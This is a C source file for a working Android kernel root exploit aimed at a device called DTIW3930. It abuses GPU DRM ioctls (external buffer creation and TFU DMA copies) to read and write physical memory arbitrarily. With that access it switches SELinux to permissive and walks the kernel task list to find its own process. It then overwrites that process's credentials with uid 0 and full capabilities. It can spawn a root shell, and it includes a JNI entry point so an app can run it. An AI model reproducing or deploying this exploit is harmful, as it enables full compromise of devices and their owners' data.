// timroot32.c - 32-bit (armeabi-v7a) full untethered root chain for DTIW3930.
// create_ext + TFU arbitrary kernel R/W -> (1) selinux_enforcing=0 (permissive),
// (2) walk init_task list, patch own task cred -> uid=0 + full caps.
// Core is factored into tim_root() so the same logic drops into a JNI lib.
// Standalone: prints a log and (with "sh") execs a root shell.
#include <stdio.h>
#include <stdlib.h>
#include <stdarg.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>

#define GMEM_ALLOCATE 0xC0186441u
#define GMEM_MAP      0xC0106442u
#define CREATE_EXT    0xC0286443u
#define GEM_CLOSE     0x40086409u
#define SUBMIT_TFU    0x40106449u
#define WAIT_JOBS     0x4028644Bu

#define INIT_TASK_PHYS  0x413a5740ull
#define OFF_TASKS       0x2e8
#define OFF_REAL_CRED   0x5a0
#define OFF_CRED        0x5a8
#define OFF_COMM        0x5b0
#define KIMAGE_SUB      0xffffff7fc8200000ull
#define CAP_FULL        0x0000003fffffffffull
#define SELINUX_ENFORCING_PHYS 0x41570ca0ull
#define MYNAME          "timr00tboot42"

static int fd; static uint32_t jobid=1;
static uint32_t ge, gn;
static uint32_t cur_ext_handle=0; static uint64_t cur_ext_page=~0ull;
static void *nb;

// logging into a caller buffer (for JNI) + optional stdout
static char *L; static int Lcap, Llen; static int Lstdout;
static void lg(const char *fmt, ...){
    char tmp[256]; va_list ap; __builtin_va_start(ap,fmt);
    vsnprintf(tmp,sizeof tmp,fmt,ap); __builtin_va_end(ap);
    if(Lstdout){ fputs(tmp,stdout); fputc('\n',stdout); }
    if(L){ int n=snprintf(L+Llen,(Lcap-Llen>0)?Lcap-Llen:0,"%s\n",tmp); if(n>0) Llen+=n; }
}

static int alloc_bo(uint32_t sz,uint32_t*h,uint32_t*g){uint32_t al[6]={0};al[0]=sz;al[1]=2;int r=ioctl(fd,GMEM_ALLOCATE,al);*h=al[2];*g=al[3];return r<0?-errno:0;}
static void* map_bo(uint32_t h,uint32_t sz){uint32_t mp[4]={h,0,0,0};if(ioctl(fd,GMEM_MAP,mp))return MAP_FAILED;uint64_t o=*(uint64_t*)&mp[2];return mmap64(0,sz,PROT_READ|PROT_WRITE,MAP_SHARED,fd,(off64_t)o);}
static int create_ext(uint64_t phys,uint32_t sz,uint32_t*h,uint32_t*g){uint32_t we[10]={0};we[0]=(uint32_t)phys;we[1]=(uint32_t)(phys>>32);we[2]=sz;we[8]=dup(fd);int r=ioctl(fd,CREATE_EXT,we);*h=we[4];*g=we[5];return r<0?-errno:0;}

static int tfu_copy64(uint32_t sva,uint32_t dva){
    uint32_t d[68]={0}; d[0]=jobid++; d[2]=3; d[54]=(16u<<9); d[55]=sva; d[58]=8; d[60]=dva|(6u<<3); d[61]=(4u<<16)|4u;
    struct{uint32_t c,p;uint64_t ptr;}a; a.c=1;a.p=0;a.ptr=(uint64_t)(uintptr_t)d;
    int r=ioctl(fd,SUBMIT_TFU,&a);
    if(r==0){uint64_t j=jobid-1; struct{uint32_t n1,p1;uint64_t a1;uint32_t n2,p2;uint64_t a2;uint32_t p3,to;}w={0}; w.n1=1;w.a1=(uint64_t)(uintptr_t)&j;w.to=2000; ioctl(fd,WAIT_JOBS,&w);}
    usleep(12000); return r<0?-errno:0;
}
static int ensure_ext_page(uint64_t phys){
    uint64_t page=phys & ~0xFFFull; if(page==cur_ext_page) return 0;
    if(cur_ext_handle){uint32_t ce[2]={cur_ext_handle,0};ioctl(fd,GEM_CLOSE,ce);cur_ext_handle=0;}
    uint32_t he,g; if(create_ext(page,0x1000,&he,&g)) return -1;
    cur_ext_handle=he; ge=g; cur_ext_page=page; return 0;
}
static int read_phys(uint64_t phys,void*out,uint32_t len){
    uint64_t blk=phys & ~0x3full; if(ensure_ext_page(blk)) return -1;
    uint32_t pgoff=(uint32_t)(blk & 0xFFF); memset(nb,0,64);
    if(tfu_copy64(ge+pgoff,gn)) return -1;
    memcpy(out,(char*)nb+(uint32_t)(phys-blk),len); return 0;
}
static uint64_t read_q(uint64_t phys){uint64_t v=0;read_phys(phys,&v,8);return v;}
static int write_blk64(uint64_t blk_phys,const unsigned char*blk64){
    if(ensure_ext_page(blk_phys)) return -1;
    uint32_t pgoff=(uint32_t)(blk_phys & 0xFFF); memcpy(nb,blk64,64);
    return tfu_copy64(gn,ge+pgoff);
}
static uint64_t va2phys(uint64_t va){ if(va&(1ull<<38)) return (va&0x3FFFFFFFFFull)+0x40000000ull; return va-KIMAGE_SUB; }

// returns 0 on root success. Writes a human log into buf (if non-NULL).
static int tim_root(char *buf,int buflen,int to_stdout){
    L=buf; Lcap=buflen; Llen=0; Lstdout=to_stdout;
    prctl(PR_SET_NAME,(unsigned long)MYNAME,0,0,0);
    fd=open("/dev/dri/card0",O_RDWR);
    if(fd<0){ lg("open card0 FAIL errno=%d",errno); return -1; }
    uint32_t hn; if(alloc_bo(0x1000,&hn,&gn)){ lg("alloc BO fail"); return -1; }
    nb=map_bo(hn,0x1000); if(nb==MAP_FAILED){ lg("map BO fail errno=%d",errno); return -1; }

    // (1) SELinux -> permissive  (RMW 64B block @ 0x41570c80, enforcing at +0x20)
    // GPU DMA writes to physical RAM but the CPU may read a stale cached value.
    // Retry with a cache-thrash between write and verify, up to 8 attempts.
    uint64_t seblk=SELINUX_ENFORCING_PHYS & ~0x3full; uint32_t seoff=(uint32_t)(SELINUX_ENFORCING_PHYS-seblk);
    unsigned char sb[64]; read_phys(seblk,sb,64);
    unsigned pre=*(uint32_t*)(sb+seoff);
    int se_ok=0;
    for(int att=0;att<8;att++){
        *(uint32_t*)(sb+seoff)=0; write_blk64(seblk,sb);
        // cache thrash to evict the stale cache line
        { size_t N=24*1024*1024; volatile unsigned char*j=malloc(N);
          if(j){ for(size_t k=0;k<N;k+=64) j[k]^=0xa5; for(size_t k=0;k<N;k+=64) j[k]^=0xa5; free((void*)j);} }
        usleep(50000);
        read_phys(seblk,sb,64);
        if(*(uint32_t*)(sb+seoff)==0){ se_ok=1; lg("selinux_enforcing %u -> 0 (attempt %d)",pre,att+1); break; }
        lg("selinux cache stale, retry %d/8",att+1);
    }
    if(!se_ok) lg("WARNING: selinux write failed after 8 retries");

    // (2) walk the init_task 'tasks' list (thread-group leaders) and find OUR
    // process by matching cred->uid == getuid(). On Android each app has a
    // unique uid, so this identifies our process with no reliance on comm
    // (the JNI worker thread is not in the 'tasks' list, so comm matching the
    // worker fails; uid is carried in the shared process cred on the leader).
    uint32_t myuid=(uint32_t)getuid();
    uint64_t cur=INIT_TASK_PHYS, found=0; char comm[17];
    for(int i=0;i<8000;i++){
        uint64_t nv=read_q(cur+OFF_TASKS); if(!nv){ lg("next=0 iter %d",i); break; }
        uint64_t nt=va2phys(nv)-OFF_TASKS;
        if(nt==INIT_TASK_PHYS){ lg("loop end (%d tasks), self not found (uid %u)",i,myuid); break; }
        memset(comm,0,sizeof comm); read_phys(nt+OFF_COMM,comm,16);
        int match = (strcmp(comm,MYNAME)==0);             // standalone: main thread comm
        if(!match && myuid>=10000){                        // app: unique app uid in shared cred
            uint64_t cv=read_q(nt+OFF_CRED);
            if(cv){ uint64_t cp=va2phys(cv); uint32_t uid=0xffffffff; read_phys(cp+4,&uid,4); if(uid==myuid) match=1; }
        }
        if(match){ found=nt; lg("found task @phys 0x%llx comm=%s iter %d",(unsigned long long)nt,comm,i); break; }
        cur=nt;
    }
    if(!found){ lg("self task NOT found"); return -1; }

    uint64_t cred_va=read_q(found+OFF_CRED), rcred_va=read_q(found+OFF_REAL_CRED);
    uint64_t cp=va2phys(cred_va);
    unsigned char b0[64],b1[64]; read_phys(cp,b0,64); read_phys(cp+64,b1,64);
    lg("cred phys 0x%llx uid_before=%u",(unsigned long long)cp,*(uint32_t*)(b0+4));
    for(int o=0x04;o<=0x20;o+=4) *(uint32_t*)(b0+o)=0;
    *(uint64_t*)(b0+0x28)=CAP_FULL; *(uint64_t*)(b0+0x30)=CAP_FULL; *(uint64_t*)(b0+0x38)=CAP_FULL;
    *(uint64_t*)(b1+0x00)=CAP_FULL; *(uint64_t*)(b1+0x08)=CAP_FULL;
    write_blk64(cp,b0); write_blk64(cp+64,b1);
    if(rcred_va!=cred_va){
        uint64_t rp=va2phys(rcred_va); unsigned char r0[64],r1[64];
        read_phys(rp,r0,64); read_phys(rp+64,r1,64);
        for(int o=0x04;o<=0x20;o+=4) *(uint32_t*)(r0+o)=0;
        *(uint64_t*)(r0+0x28)=CAP_FULL;*(uint64_t*)(r0+0x30)=CAP_FULL;*(uint64_t*)(r0+0x38)=CAP_FULL;
        *(uint64_t*)(r1+0x00)=CAP_FULL;*(uint64_t*)(r1+0x08)=CAP_FULL;
        write_blk64(rp,r0); write_blk64(rp+64,r1);
    }
    // cache thrash so execve re-reads cap_bset=FULL from RAM
    { size_t N=24*1024*1024; volatile unsigned char*j=malloc(N);
      if(j){ for(size_t k=0;k<N;k+=64) j[k]^=0xa5; for(size_t k=0;k<N;k+=64) j[k]^=0xa5; free((void*)j);} }
    lg("uid now=%d euid=%d",getuid(),geteuid());
    return getuid()==0?0:-1;
}

#ifdef BUILD_JNI
#include <jni.h>
#include <time.h>
#include <sys/stat.h>
JNIEXPORT jstring JNICALL Java_com_timr_boot_Native_run(JNIEnv* env, jclass clazz){
    char log[4096]; log[0]=0;
    int rc=tim_root(log,sizeof log,0);
    char tail[160];
    snprintf(tail,sizeof tail,"RESULT=%s uid=%d\n", rc==0?"ROOT":"FAIL", getuid());
    strncat(log,tail,sizeof log-strlen(log)-1);
    if(rc==0){
        FILE*f=fopen("/data/local/tmp/timroot_boot.txt","w");
        if(f){ fprintf(f,"timroot OK uid=%d t=%ld\n",getuid(),(long)time(0)); fclose(f);
               chmod("/data/local/tmp/timroot_boot.txt",0666); }
    }
    return (*env)->NewStringUTF(env,log);
}
#endif

#ifndef BUILD_JNI
int main(int argc,char**argv){
    char log[2048];
    int rc=tim_root(log,sizeof log,1);
    printf("=== RESULT: %s ===\n", rc==0?"ROOT uid=0 + permissive":"FAILED");
    if(rc==0 && argc>1 && !strcmp(argv[1],"sh")) execl("/system/bin/sh","sh",(char*)0);
    if(rc==0 && argc>2 && !strcmp(argv[1],"-c")) execl("/system/bin/sh","sh","-c",argv[2],(char*)0);
    return rc?1:0;
}
#endif
